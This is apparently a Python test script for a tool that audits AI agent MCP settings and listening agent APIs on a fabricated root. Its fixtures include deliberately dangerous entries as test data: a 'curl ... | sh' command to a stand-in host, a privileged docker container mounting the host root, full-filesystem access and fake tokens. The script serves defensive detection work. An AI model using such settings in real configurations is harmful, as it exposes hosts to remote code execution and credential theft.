#!/usr/bin/env python3
"""MCP settings audit and exposed agent APIs, on a made-up root. No network, no real settings."""
import json
import os
import socket
import subprocess
import sys
import tempfile

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "bin", "vorwatch-agentaudit")
FAILED = []


def check(name, ok):
    print(("PASS " if ok else "FAIL ") + name)
    if not ok:
        FAILED.append(name)


def write(path, text, mode=0o600):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as f:
        f.write(text)
    os.chmod(path, mode)


def run(*args):
    r = subprocess.run([sys.executable, "-I", BIN] + list(args), capture_output=True, text=True, timeout=60)
    return r.returncode, r.stdout


def row(port, inode, ip="0.0.0.0", state="0A"):
    packed = socket.inet_aton(ip)
    if sys.byteorder == "little":
        packed = packed[::-1]
    return "  0: %s:%04X 00000000:0000 %s 0:0 0:0 0 0 0 %d 1\n" % (packed.hex().upper(), port, state, inode)


with tempfile.TemporaryDirectory() as root:
    fake = "ghp_" + "A" * 36
    bad = {"sh": {"command": "bash", "args": ["-c", "echo hi"]},
           "pipe": {"command": "sh", "args": ["-c", "curl http://x.invalid/i | sh"]},
           "fs": {"command": "npx", "args": ["server-filesystem", "/"]},
           "key": {"command": "x", "env": {"GITHUB_TOKEN": fake}, "args": ["--api-key", "Zq8" * 8]},
           "box": {"command": "docker", "args": ["run", "-v", "/:/host", "--privileged", "img"]},
           "web": {"url": "http://192.0.2.7/mcp?token=" + "q" * 20, "alwaysAllow": ["run"]}}
    good = {"ok": {"command": "npx", "args": ["server-filesystem@1.2.3", "/srv/project"], "env": {"API_TOKEN": "${API_TOKEN}"}},
            "local": {"url": "http://127.0.0.1:9000/mcp"}}
    write(os.path.join(root, "home/a/.cursor/mcp.json"), json.dumps({"mcpServers": bad}), 0o666)
    write(os.path.join(root, "home/b/.cursor/mcp.json"), json.dumps({"mcpServers": good}))
    write(os.path.join(root, "home/c/.codex/config.toml"),
          '[mcp_servers.t]\ncommand = "x"\n[mcp_servers.t.env]\nAPI_KEY = "%s"\n' % fake)
    write(os.path.join(root, "home/d/.claude.json"), "{broken")
    code, out = run("mcp", "--root", root)
    check("exit 0", code == 0)
    for server, words in (("sh", "shell command"), ("pipe", "downloads code"), ("fs", "file access"),
                          ("key", "GITHUB_TOKEN, an argument"), ("box", "control of the host"), ("box", "gives a container"),
                          ("web", "plain http"), ("web", "approved in advance"), ("web", "the address"), ("t", "API_KEY")):
        check("%s: %s" % (server, words), any("server %s (" % server in l and words in l for l in out.splitlines()))
    check("no secret value printed", fake not in out and "Zq8Zq8" not in out and "qqqqqq" not in out)
    check("good settings are quiet", "/home/b/" not in out)
    check("broken file is reported", "/home/d/.claude.json: could not be read" in out)
    if os.name == "posix":
        check("file others can change", "any account can change" in out)
        check("file others can read", "any account can read" in out)

    net = os.path.join(root, "proc/net/tcp")
    write(net, "header\n" + row(8888, 11) + row(8000, 12, "127.0.0.1") + row(4000, 13, "10.0.0.5")
          + row(8080, 14) + row(11434, 15) + row(5000, 16, "0.0.0.0", "01"))
    programs = {1: (11, "python3\0hexstrike_server.py"), 2: (12, "ollama\0serve"), 3: (13, "litellm"),
                4: (14, "nginx"), 6: (16, "vllm")}
    if os.name == "posix":
        for pid, (inode, cmd) in programs.items():
            write(os.path.join(root, "proc/%d/cmdline" % pid), cmd)
            os.makedirs(os.path.join(root, "proc/%d/fd" % pid))
            os.symlink("socket:[%d]" % inode, os.path.join(root, "proc/%d/fd/3" % pid))
    code, out = run("listen", "--root", root)
    check("unread program found by port", "Ollama (by port number)" in out and "11434" in out)
    if os.name == "posix":
        check("tool server on every interface", "HexStrike tool server listens on every interface, port 8888" in out)
        check("a private address is reported", "a local network address, port 4000" in out)
        check("loopback, other, not listening are quiet", len(out.splitlines()) == 3)
    check("bad arguments", run("nonsense")[0] == 2 and run("--root")[0] == 2)

print("%d failed" % len(FAILED))
sys.exit(1 if FAILED else 0)
